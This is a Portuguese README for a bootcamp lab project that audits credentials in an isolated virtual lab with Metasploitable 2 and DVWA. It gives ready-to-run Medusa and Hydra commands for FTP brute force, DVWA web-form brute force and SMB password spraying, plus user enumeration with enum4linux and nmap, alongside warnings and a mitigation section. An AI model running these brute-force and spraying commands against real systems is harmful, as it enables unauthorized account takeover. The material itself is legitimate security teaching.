# 🔐 Auditoria de Força Bruta com Medusa e Kali Linux

Projeto prático de auditoria de força bruta com **Kali Linux** e **Medusa** em ambiente de laboratório isolado (rede host-only), tendo **Metasploitable 2** e **DVWA** como alvos vulneráveis. O repositório documenta três cenários — **força bruta em FTP**, **força bruta em formulário web (DVWA)** e **password spraying em SMB com enumeração de usuários** — incluindo wordlists, scripts, validação dos acessos com `smbclient` e recomendações de mitigação. Projeto do desafio da **DIO**, com finalidade exclusivamente educacional e defensiva.

> ⚠️ **Aviso ético e legal**
> Todo o conteúdo deste repositório tem finalidade **exclusivamente educacional e defensiva**. Os testes foram executados **entre máquinas virtuais próprias, em rede isolada (host-only), sem acesso à internet ou a redes de terceiros**. Realizar ataques de força bruta contra sistemas, serviços ou contas sem **autorização formal** é crime (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Lei nº 14.155/2021). Use este material apenas em ambientes que você possui ou está autorizado a testar.

---

## 📑 Sumário

- [Objetivos](#-objetivos)
- [Arquitetura do laboratório](#-arquitetura-do-laboratório)
- [Etapa 0 — Preparação do ambiente](#-etapa-0--preparação-do-ambiente)
- [Cenário 1 — Força bruta em FTP](#-cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Força bruta em formulário web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
- [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb-com-enumeração-de-usuários)
- [Validação dos acessos](#-validação-dos-acessos)
- [Análise de resultados](#-análise-de-resultados)
- [Medidas de mitigação](#-medidas-de-mitigação)
- [Estrutura do repositório](#-estrutura-do-repositório)
- [Referências](#-referências)

---

## 🎯 Objetivos

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o **Kali Linux** e o **Medusa** para auditoria de credenciais em ambiente controlado;
- Documentar o processo técnico de forma clara e reproduzível;
- Reconhecer vulnerabilidades comuns (senhas fracas, serviços expostos, ausência de bloqueio) e propor mitigações.

---

## 🧭 Arquitetura do laboratório

```
        ┌─────────────────────────┐        Rede Host-only / Interna
        │      Kali Linux         │        (ex.: 192.168.56.0/24)
        │   (Atacante/Auditor)    │
        │   192.168.56.101        │
        └───────────┬─────────────┘
                    │  (sem acesso à internet)
                    ▼
        ┌─────────────────────────┐
        │     Metasploitable 2    │   Serviços: FTP (21), SMB (139/445),
        │        (Alvo)           │             DVWA via HTTP (80)
        │   192.168.56.102        │
        └─────────────────────────┘
```

| Máquina          | Papel                | IP (exemplo)      |
|------------------|----------------------|-------------------|
| Kali Linux       | Atacante / auditor   | `192.168.56.101`  |
| Metasploitable 2 | Alvo vulnerável      | `192.168.56.102`  |

> Substitua os IPs pelos da **sua** rede. Descubra-os com `ip a` (Kali) e `ifconfig` (Metasploitable 2).

**Ferramentas utilizadas:** `nmap`, `medusa`, `smbclient`, `enum4linux`, `ftp`.

---

## 🛠️ Etapa 0 — Preparação do ambiente

### Rede isolada
No VirtualBox, configure **as duas VMs** com adaptador **Host-only** (`vboxnet0`) ou **Rede interna**. Isso garante comunicação entre elas sem expor o Metasploitable 2 (intencionalmente inseguro) a nenhuma rede real.

### Descobrir IPs e testar conectividade
```bash
# No Kali
ip a

# No Metasploitable 2 (login: msfadmin / msfadmin)
ifconfig

# Do Kali, testar comunicação (4 pacotes)
ping -c 4 192.168.56.102
```

### Mapear os serviços do alvo
```bash
# Varredura de versões nas portas dos serviços auditados
nmap -sV -p 21,80,139,445 192.168.56.102
```

**Saída esperada (ilustrativa):**
```
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) ...)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X
```
> As saídas marcadas como *ilustrativas* são exemplos. Nos seus prints, use os valores reais observados nas suas VMs.

### Verificar as ferramentas
```bash
medusa -V            # versao do Medusa
smbclient --version  # versao do smbclient
medusa -d            # lista os modulos disponiveis (confirme: ftp, smbnt, web-form)
medusa -M smbnt -q   # ajuda especifica do modulo SMB
medusa -M web-form -q # ajuda especifica do modulo de formulario web
```
> ℹ️ **Atenção às versões:** os parâmetros de cada módulo (principalmente o `web-form`) **variam entre versões** do Medusa. Sempre confira a saída de `medusa -M <modulo> -q` da sua instalação antes de montar o comando.

---

## 📂 Wordlists

Força bruta depende de boas wordlists. Para o lab, usamos listas **pequenas e fictícias** com senhas previsíveis (`wordlists/usuarios.txt` e `wordlists/senhas.txt`).

```bash
cat wordlists/usuarios.txt
cat wordlists/senhas.txt

# Verificar formatacao (fim de linha Unix = '$'; evitar CRLF do Windows '^M$')
cat -A wordlists/senhas.txt

# Corrigir CRLF, se necessario
sed -i 's/\r$//' wordlists/*.txt
```
> O erro mais comum do lab é a wordlist salva em formato Windows (CRLF): a senha vira `msfadmin\r` e nenhuma autenticação funciona. Sempre valide com `cat -A`.

---

## 🟢 Cenário 1 — Força bruta em FTP

**Serviço:** `vsftpd` na porta **21** do Metasploitable 2.

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f
```

**Parâmetros:**
| Flag | Significado |
|------|-------------|
| `-h` | IP do **host** alvo (apenas a sua VM) |
| `-U` | arquivo de **usuários** (maiúsculo = lista) |
| `-P` | arquivo de **senhas** (maiúsculo = lista) |
| `-M ftp` | **módulo** de autenticação FTP |
| `-t 4` | 4 tentativas **paralelas** (conservador) |
| `-f` | **para** na primeira credencial válida por host |

**Resultado esperado (ilustrativo):**
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

**Validação manual:**
```bash
ftp 192.168.56.102
# informe o usuario e a senha encontrados; '230 Login successful' confirma o acesso
```

---

## 🟡 Cenário 2 — Força bruta em formulário web (DVWA)

**Alvo:** tela de login / página *Brute Force* do **DVWA** (nível de segurança **Low**), servida via HTTP.

O ataque a formulário web é diferente dos serviços de rede: a resposta é sempre "HTTP 200", então a ferramenta precisa distinguir sucesso de falha por uma **string na página** (ex.: a mensagem de erro de login). O DVWA ainda exige um **cookie de sessão** (`PHPSESSID`) e o cookie `security=low`.

### Opção A — Medusa (módulo `web-form`)

```bash
# Confirme antes os parametros EXATOS da sua versao:
medusa -M web-form -q

# Exemplo conceitual (ajuste FORM, FORM-DATA, DENY-SIGNAL e cookie conforme a sua versao/DVWA):
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M web-form -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m "HEADER:Cookie: PHPSESSID=SEU_PHPSESSID; security=low"
```
> ⚠️ A sintaxe do `web-form` **muda entre versões** do Medusa e é sensível ao cookie de sessão do DVWA. Se o módulo não estiver disponível ou os parâmetros divergirem, use a Opção B.

### Opção B — Hydra (alternativa amplamente documentada para DVWA)

O desafio permite adaptar ferramentas. Para formulário HTTP GET, o Hydra costuma ser mais direto:

```bash
hydra -L wordlists/usuarios.txt -P wordlists/senhas.txt 192.168.56.102 \
  http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=SEU_PHPSESSID; security=low"
```

**Como obter o cookie:** faça login no DVWA pelo navegador, abra as *DevTools → Application/Storage → Cookies* e copie o valor de `PHPSESSID`; ajuste `security=low` em *DVWA Security*.

**Resultado esperado (ilustrativo):** a credencial válida (ex.: `admin / password`) é destacada como *login:*/*password:* válido.

---

## 🔵 Cenário 3 — Password spraying em SMB (com enumeração de usuários)

**Diferença conceitual:** força bruta testa *muitas senhas* para *um usuário*; **password spraying** testa *uma senha comum* contra *muitos usuários*. É mais furtivo e **evita o bloqueio por conta**, pois cada usuário recebe poucas tentativas.

### 3.1 Enumerar usuários
```bash
enum4linux -U 192.168.56.102
# ou, via nmap:
nmap --script smb-enum-users -p 445 192.168.56.102
```
Use os nomes descobertos para refinar `wordlists/usuarios.txt`.

### 3.2 Spraying com uma senha
```bash
# -p (minusculo) = UMA senha para TODA a lista de usuarios
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -p "msfadmin" -M smbnt -t 2
```

**Parâmetros-chave:** `-M smbnt` (módulo SMB), `-U` lista de usuários, `-p` **uma** senha, `-t 2` paralelismo baixo (o Samba antigo do Metasploitable é instável com muitas conexões).

**Resultado esperado (ilustrativo):**
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

---

## ✅ Validação dos acessos

Todo resultado do Medusa é uma **hipótese até ser validado por outra ferramenta** — isso evita falso positivo.

```bash
# Listar compartilhamentos SMB com a credencial encontrada
smbclient -L //192.168.56.102/ -U msfadmin

# Conectar a um share
smbclient //192.168.56.102/tmp -U msfadmin
```

**Teste de falso positivo (essencial):** repita o comando com uma **senha errada**. Se mesmo assim listar os compartilhamentos, o servidor aceita **acesso Guest/anônimo** — ou seja, o "SUCCESS" pode não refletir a senha correta.

**Diferencie três coisas:**
1. **Autenticação válida** — o servidor aceitou usuário + senha;
2. **Acesso ao recurso** — depende das permissões do share (pode dar `NT_STATUS_ACCESS_DENIED` mesmo autenticado — *autenticação ≠ autorização*);
3. **Acesso anônimo/Guest** — o serviço aceita qualquer credencial.

| Mensagem do smbclient | Significado |
|-----------------------|-------------|
| Lista os shares | credencial válida |
| `NT_STATUS_LOGON_FAILURE` | senha incorreta |
| `NT_STATUS_ACCESS_DENIED` | autenticou, sem permissão naquele recurso |

---

## 📸 Evidências de execução

Capturas reais do laboratório executado (Kali `192.168.56.101` → Metasploitable `192.168.56.102`):

| # | Etapa | Evidência |
|---|-------|-----------|
| 1 | Descoberta de hosts (`nmap -sn`) | ![Descoberta de hosts](images/01-nmap-descoberta-hosts.jpg) |
| 2 | Varredura de serviços/versões (`nmap -sV`) | ![Serviços e versões](images/02-nmap-servicos-versoes.jpg) |
| 3 | Wordlists de usuários e senhas | ![Wordlists](images/03-wordlists.jpg) |
| 4 | **Força bruta FTP com Medusa — `msfadmin:msfadmin` [SUCCESS]** | ![Medusa FTP](images/04-medusa-ftp-success.jpg) |
| 5 | **Password spraying SMB com Medusa — [SUCCESS]** | ![Medusa SMB](images/05-medusa-smb-spraying-success.jpg) |
| 6 | Validação do acesso com `smbclient` | ![Validação smbclient](images/06-smbclient-validacao.jpg) |

---

## 📊 Análise de resultados

| Cenário | Serviço/Porta | Técnica | Credencial (exemplo) | Status |
|---------|---------------|---------|----------------------|--------|
| 1 | FTP / 21 | Força bruta (Medusa `ftp`) | `msfadmin / msfadmin` | ✅ válida |
| 2 | HTTP / 80 (DVWA) | Força bruta em formulário | `admin / password` | ✅ válida |
| 3 | SMB / 445 | Password spraying (`smbnt`) | `msfadmin / msfadmin` | ✅ válida |

> Preencha a tabela com os **seus** resultados reais e anexe as evidências (prints) em [`/images`](images/).

**Vulnerabilidades identificadas:** senhas fracas/padrão; serviços de autenticação expostos sem limite de tentativas; versões de software desatualizadas (vsftpd 2.3.4, Samba antigo); possível acesso anônimo no SMB.

---

## 🛡️ Medidas de mitigação

- **Política de senhas:** exigir comprimento/complexidade, proibir senhas padrão, incentivar gerenciadores de senha e *passphrases*.
- **Bloqueio inteligente / rate limiting:** travar ou atrasar após N tentativas (cuidado para não virar DoS).
- **MFA (autenticação multifator):** onde o protocolo permitir — torna a senha isolada insuficiente.
- **Proteções em aplicações web:** CAPTCHA, tokens CSRF, bloqueio de conta e **WAF** inviabilizam a força bruta vista no DVWA.
- **Segmentação de rede:** FTP/SMB nunca expostos à internet; restringir por firewall/VLAN a quem precisa.
- **Monitoramento de logs:** alertar em picos de falha de autenticação (assinatura clássica de brute force/spraying).
- **Atualização e *hardening*:** desligar SMBv1, remover serviços legados (FTP em texto claro → preferir SFTP/FTPS), manter pacotes corrigidos.

---

## 🗂️ Estrutura do repositório

```
.
├── README.md                     # esta documentação
├── wordlists/
│   ├── usuarios.txt              # lista de usuários (fictícia)
│   └── senhas.txt                # lista de senhas fracas (fictícia)
├── scripts/
│   ├── bruteforce_ftp.sh         # auditoria FTP com Medusa
│   ├── passwordspray_smb.sh      # password spraying SMB
│   └── validar_smb.sh            # validação com smbclient
├── images/                       # capturas de tela das execuções
└── .gitignore
```

Tornar os scripts executáveis:
```bash
chmod +x scripts/*.sh
./scripts/bruteforce_ftp.sh 192.168.56.102
```

---

## 📚 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 (documentação Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

## 🤝 Autoria e transparência

Este projeto foi desenvolvido por **Talisom** como parte do bootcamp de Cibersegurança da **DIO**.

Declaro, de forma transparente, que a **organização do repositório, a estruturação e a redação técnica da documentação contaram com o auxílio do Claude (assistente de IA da Anthropic)**, utilizado como ferramenta de apoio ao estudo e à escrita. Todo o conteúdo foi lido, compreendido e revisado por mim, e a execução prática em ambiente de laboratório é de minha responsabilidade.

O uso de IA aqui seguiu um propósito **educacional**: acelerar a documentação e consolidar o aprendizado dos conceitos, e não substituir o entendimento do tema.

---

> Projeto desenvolvido para fins de estudo no bootcamp da **DIO**. Uso restrito a ambientes de laboratório autorizados.
